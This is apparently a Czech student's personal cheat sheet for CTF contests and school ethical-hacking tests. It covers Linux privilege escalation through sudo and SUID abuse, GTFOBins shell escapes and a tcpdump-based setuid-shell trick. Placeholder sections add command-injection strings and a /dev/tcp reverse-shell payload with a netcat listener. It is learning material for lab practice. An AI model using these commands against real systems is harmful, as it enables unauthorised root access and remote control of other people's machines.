# 🛡️ Můj CTF Cheat Sheet (Školní test)

Tento dokument slouží jako můj osobní tahák pro etický hacking, CTF soutěže a školní testy. 
Postupně ho rozšiřuji o nové techniky.

---

## 🔥 1. Privilege Escalation (Eskalace privilegií)

**Cíl:** Získat nejvyšší práva (root/administrátor) z běžného uživatelského účtu.
**Důkaz úspěchu:** Příkaz `whoami` vypíše `root` (nebo `id` ukáže `uid=0`).

### Krok 1: Průzkum (Enumeration) - VŽDY PRVNÍ
Než začneme útočit, musíme zjistit, kde jsme a co smíme:
*   `id` - Zjistí, za koho jsem přihlášen a do jakých skupin patřím.
*   `sudo -l` - **ZLATÝ PŘÍKAZ**. Zjistí, jaké programy smím spustit s právy roota (často bez hesla - `NOPASSWD`).

### Krok 2: Metoda SUDO (Nejčastější cesta)
Pokud v `sudo -l` uvidím seznam programů (např. `/usr/bin/less`, `/usr/bin/vim`), znamená to, že administrátor udělal chybu. Tyto "nevinné" programy totiž umí spustit shell.

**Postup:**
1. Jdu na [GTFOBins](https://gtfobins.github.io/).
2. Do vyhledávače zadám název programu (např. `less`).
3. Kliknu na záložku **Sudo**.
4. Zkopíruji příkaz pro **Shell**.

#### 🚀 Rychlé příkazy pro nejčastější binárky (Naučit se nazpaměť!):
*   **Vim (editor):** `sudo vim -c ':!/bin/sh'`
*   **Less / More / Man (čtečky):** `sudo less /etc/passwd` -> uvnitř programu napiš `!sh`
*   **Find (hledání):** `sudo find . -exec /bin/sh \; -quit`
*   **Awk (textový nástroj):** `sudo awk 'BEGIN {system("/bin/sh")}'`
*   **Python:** `sudo python3 -c 'import os; os.system("/bin/sh")'`
*   **Nano (editor):** Uvnitř napsat `Ctrl+R`, `Ctrl+A`, pak `reset; sh 1>&0 2>&0` a Enter.

#### 🐢 Složitější binárka: tcpdump (Ověřený postup z Haxagonu)
Pokud v `sudo -l` uvidím `/usr/bin/tcpdump`, použiji tento 3-krokový postup:
1. **Vytvoření škodlivého skriptu:**
   `echo 'cp /bin/sh /tmp/sh; chmod +s /tmp/sh' > /tmp/exploit`
2. **Spuštění zranitelnosti (probudit tcpdump):**
   `sudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z /tmp/exploit -Z root`
   *(Pokud to visí, zmáčknu Enter, aby to zachytilo packet).*
3. **Spuštění rootovského shellu:**
   `/tmp/sh -p`

### Krok 3: Metoda SUID (Druhá nejčastější)
SUID (Set Owner User ID) je speciální oprávnění souboru. Když ho spustíš, běží s právy roota, i když jsi obyčejný uživatel.

1. **Jak najít SUID soubory:**
   `find / -perm -4000 -type f 2>/dev/null`
2. **Zneužití:**
   Pokud v seznamu najdu zajímavý program (např. `find`, `nmap`, `bash`), jdu na GTFOBins, zadám název, kliknu na **SUID** a zkopíruji příkaz.
   *Příklad pro `find`:* `./find . -exec /bin/sh -p \; -quit` *(Všimni si parametru `-p`, ten zachová root práva!)*

### Krok 4: Získání vlajky (Flag)
Jakmile jsem root (`whoami` -> `root`), hledám vlajku. Většinou bývá v rootovské složce.
*   `cd /root`
*   `ls -la`
*   `cat /root/flags/flag1` (nebo jiný název souboru)

---

## 📡 2. Command Injection (Zatím neprobrané - doplníme)
*Zde bude postup pro vkládání systémových příkazů přes formuláře (např. `; id`, `| whoami`).*

---

## 🐚 3. Reverse Shell (Zatím neprobrané - doplníme)
*Zde bude postup, jak si otevřít posluchač (`nc -lvnp 4444`) a poslat payload (`bash -i >& /dev/tcp/IP/4444 0>&1`).*

---

## 🛠️ 4. Různé (Tipy a triky)
*   **SSH chyba "no matching host key type":** Když se nemůžu připojit ke starému serveru, použiji: `ssh -oHostKeyAlgorithms=+ssh-rsa user@IP`
*   **Vytvoření dočasného souboru:** `echo "text" > /tmp/soubor` (složka `/tmp/` je vždy zapisovatelná).
